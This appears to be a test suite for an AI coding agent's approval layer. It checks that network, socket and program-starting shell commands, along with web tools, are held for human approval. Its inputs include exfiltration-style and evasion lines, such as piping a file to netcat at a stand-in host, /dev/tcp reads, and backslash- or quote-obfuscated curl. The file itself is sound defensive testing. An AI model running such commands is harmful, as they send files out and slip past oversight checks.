import { afterEach, describe, expect, test } from "bun:test";
import { staysOnThisComputer } from "./held-call";
import { disableInfiniteMode, enableInfiniteMode } from "./index";
import { _resetTuiApprovalChannel, registerTuiApprovalHandler } from "./tui-approval-channel";
import { webApprovalRefusal } from "./web-approval";

const local = (tool: string, args: Record<string, unknown> = {}) => staysOnThisComputer(tool, args);

describe("which calls stay on this computer (#201)", () => {
	test("reading and writing here does", async () => {
		for (const t of ["read_file", "write_file", "git_diff", "recall", "speak"])
			expect([t, await local(t)]).toEqual([t, true]);
		for (const command of ["ls -la", "cat notes.txt", "git status", "rg canary"])
			expect([command, await local("run_command", { command })]).toEqual([command, true]);
		expect(await local("spawn_agent", { task: "x" })).toBe(true);
	});

	test("anything else is asked about, a tool nobody listed included", async () => {
		for (const t of [
			"web_search",
			"web_fetch",
			"mcp_call_tool",
			"mcp__notes__add",
			"a_plug_tool",
			"browser_open",
			"desktop_type",
			"write_terminal",
			"git_push",
			"git_commit", // its hooks are scripts
			"gh_issue_create",
			"post_message",
			"compare_layout", // renders a page, which can load an address
			"enable_infinite_mode",
		])
			expect([t, await local(t)]).toEqual([t, false]);
	});

	test("a tool that can start a program the project names is asked about", async () => {
		for (const t of [
			"git_add",
			"lsp_goto_definition",
			"lsp_find_references",
			"lsp_hover",
			"lsp_document_symbols",
			"lsp_diagnostics",
		])
			expect([t, await local(t)]).toEqual([t, false]);
		expect(await local("mcp_list_tools")).toBe(true);
		process.env.EIGHT_MCP_LEAN = "1"; // now it starts the servers
		const lean = await local("mcp_list_tools");
		Reflect.deleteProperty(process.env, "EIGHT_MCP_LEAN");
		expect(lean).toBe(false);
	});

	test("a shell command that reads, but can start such a program or open a socket, is asked about", async () => {
		for (const command of [
			"git show",
			"git log -p",
			"git -C sub status",
			"cd sub && git status",
			"git status; ls",
			"g\\it status",
			"c\\url -s http://127.0.0.1:9/?q=x",
			"cat < /dev/tcp/127.0.0.1/80",
			"cat < /dev/t'c'p/127.0.0.1/80",
			"sort --compress-program=./x a.txt",
			"rg --hostname-bin=./x --hyperlink-format=default a",
			"cat a.txt > /tmp/held-x", // could change a file git reads while it starts
		]) {
			expect([command, await local("run_command", { command })]).toEqual([command, false]);
			expect(await local("background_start", { command })).toBe(false);
		}
		for (const command of ["git diff --staged", "git --version", "cat git/a.txt 2>/dev/null"])
			expect([command, await local("run_command", { command })]).toEqual([command, true]);
	});

	test("a shell command that is not plainly read-only is asked about, by every route", async () => {
		for (const command of [
			"curl -s http://127.0.0.1:11434/?q=x",
			"wget -qO- http://example.invalid/?q=x",
			"sh send.sh",
			"python3 -c 'import socket'",
			"bun run send.ts",
			"cat a.txt | nc example.invalid 80",
			"nslookup heron.example.invalid",
			"git push origin main",
			"ls; ssh example.invalid",
			"echo $(curl example.invalid)",
		]) {
			expect([command, await local("run_command", { command })]).toEqual([command, false]);
			expect(await local("background_start", { command })).toBe(false);
			expect(await local("spawn_agent", { runtime: "shell", task: command })).toBe(false);
		}
		expect(await local("spawn_agent", { runtime: "claude", task: "x" })).toBe(false);
	});
});

describe("the yes", () => {
	afterEach(() => {
		_resetTuiApprovalChannel();
		disableInfiniteMode();
		Reflect.deleteProperty(process.env, "EIGHT_UNATTENDED");
	});
	const infinite = { isInfiniteMode: () => true, requestPermission: async () => true };
	const held = { held: false, staysHere: true, mayRead: () => false };

	test("search and fetch ask in Infinite mode, show the exact call, and take the answer", async () => {
		enableInfiniteMode();
		const shown: Array<string | undefined> = [];
		let answer: "approve" | "deny" | "unfit" = "approve";
		registerTuiApprovalHandler(async (r) => {
			shown.push(r.command);
			return answer;
		});
		for (const t of ["web_search", "web_fetch"] as const) {
			answer = "approve";
			expect(await webApprovalRefusal(infinite, t, "canary", held)).toBeNull();
			for (answer of ["deny", "unfit"] as const)
				expect(await webApprovalRefusal(infinite, t, "canary", held)).toContain("was not run");
		}
		expect(new Set(shown)).toEqual(new Set(["web_search canary", "web_fetch canary"]));
		// Synced notes count the same (#224).
		const notes = { held: true, mustStay: true, mayRead: () => true };
		answer = "deny";
		expect(await webApprovalRefusal(infinite, "web_search", "canary", notes)).toContain("not run");
		// Control: any other conversation keeps Infinite mode's answer, and no card.
		const n = shown.length;
		expect(await webApprovalRefusal(infinite, "web_search", "canary")).toBeNull();
		expect(shown.length).toBe(n);
	});

	test("nobody there: no, whatever is registered", async () => {
		expect(await webApprovalRefusal(infinite, "web_search", "canary", held)).toContain("not run");
		registerTuiApprovalHandler(async () => "approve");
		process.env.EIGHT_UNATTENDED = "1";
		expect(await webApprovalRefusal(infinite, "web_search", "canary", held)).toContain("not run");
	});
});
